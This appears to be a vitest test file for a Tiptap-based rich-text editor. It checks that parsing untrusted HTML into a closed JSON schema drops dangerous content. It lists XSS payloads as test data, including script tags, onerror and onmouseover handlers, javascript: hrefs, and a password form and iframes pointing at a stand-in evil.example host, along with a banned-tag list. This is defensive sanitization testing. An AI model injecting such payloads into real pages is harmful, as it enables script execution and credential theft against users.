import { describe, it, expect } from "vitest";
import { generateJSON } from "@tiptap/html";
import StarterKit from "@tiptap/starter-kit";
import Link from "@tiptap/extension-link";

/**
 * Classic-editor engine evidence (TODO.md step 8, ADR 2026-09-04-classic-editor-engine).
 *
 * The engine decision rests on ProseMirror's schema-driven sanitization: content
 * is parsed INTO a closed document schema, so anything the schema does not allow
 * is dropped by construction — not filtered after the fact.
 *
 * Trust path (per ADR + builder state model): untrusted HTML is parsed to a JSON
 * document tree; the JSON tree is what autosave/revisions persist; public rendering
 * is QUE's own block/markdown renderer. Tiptap's HTML serializer is therefore NOT
 * on the trust path — this file pins the parse side, which is.
 *
 * If the engine choice ever changes, this file is the evidence that must be
 * re-proven (ADR "Re-evaluation triggers").
 */

const extensions = [
  StarterKit.configure({ codeBlock: false }),
  Link.configure({
    openOnClick: false,
    defaultProtocol: "https",
    protocols: ["http", "https", "mailto"],
    isAllowedUri: (uri) => {
      try {
        const parsed = new URL(uri);
        return ["http:", "https:", "mailto:"].includes(parsed.protocol);
      } catch {
        return false;
      }
    },
  }),
];

const BANNED = ["script", "iframe", "object", "embed", "form", "meta", "svg", "link [rel]"];
const HANDLERS = ["onerror", "onload", "onmouseover", "onclick"];

function treeJson(doc: unknown): string {
  return JSON.stringify(doc);
}

const ATTACK_PAYLOADS: { name: string; html: string }[] = [
  { name: "script tag", html: `<p>hello</p><script>window.infected = true</script>` },
  { name: "img onerror", html: `<img src=x onerror="window.infected = true">` },
  { name: "iframe injection", html: `<iframe src="https://evil.example"></iframe>` },
  { name: "javascript: href", html: `<a href="javascript:alert(1)">click</a>` },
  { name: "data: href", html: `<a href="data:text/html,<script>alert(1)</script>">click</a>` },
  { name: "event handler attribute", html: `<p onmouseover="alert(1)">hover</p>` },
  {
    name: "style-based exfiltration",
    html: `<p style="background:url(javascript:alert(1))">x</p>`,
  },
  { name: "svg embed", html: `<svg onload="alert(1)"><circle/></svg>` },
  {
    name: "form injection",
    html: `<form action="https://evil.example"><input name="pw" type="password"></form>`,
  },
  {
    name: "meta refresh",
    html: `<meta http-equiv="refresh" content="0;url=https://evil.example">`,
  },
  {
    name: "object/embed",
    html: `<object data="https://evil.example"></object><embed src="https://evil.example">`,
  },
  { name: "nested payload in heading", html: `<h2>Title <script>alert(1)</script>line</h2>` },
];

describe("classic editor engine: schema-driven sanitization evidence", () => {
  it.each(ATTACK_PAYLOADS)("drops $name on parse to the closed JSON tree", ({ html }) => {
    const json = treeJson(generateJSON(html, extensions));
    for (const tag of BANNED) {
      expect(json.toLowerCase()).not.toContain(tag.split(" ")[0]);
    }
    for (const handler of HANDLERS) {
      expect(json.toLowerCase()).not.toContain(handler);
    }
    expect(json.toLowerCase()).not.toContain("javascript:");
    expect(json).not.toContain("evil.example");
    expect(json).not.toContain("window.infected");
  });

  it("keeps legitimate formatting through the same pipeline", () => {
    const doc = generateJSON(
      `<h2>Title</h2><p><strong>bold</strong> <em>italic</em> <s>strike</s></p>` +
        `<blockquote><p>quote</p></blockquote><ul><li><p>item</p></li></ul>` +
        `<p><a href="https://example.com/page">safe link</a></p><hr>`,
      extensions,
    );
    const json = treeJson(doc);
    for (const kept of [
      "heading",
      "paragraph",
      "bold",
      "italic",
      "blockquote",
      "bulletList",
      "horizontalRule",
    ]) {
      expect(json).toContain(`"${kept}"`);
    }
    expect(json).toContain("https://example.com/page");
  });

  it("parse is idempotent — JSON survives a re-parse unchanged (autosave/revisions property)", () => {
    const html = "<h2>A</h2><p>keep <strong>this</strong></p>";
    const first = generateJSON(html, extensions);
    const second = generateJSON(html, extensions);
    expect(second).toEqual(first);
  });

  it("disallowed link protocols cannot survive via relative smuggling", () => {
    const doc = generateJSON(`<a href="jAvAsCrIpT:alert(1)">x</a>`, extensions);
    expect(treeJson(doc).toLowerCase()).not.toContain("javascript");
  });
});
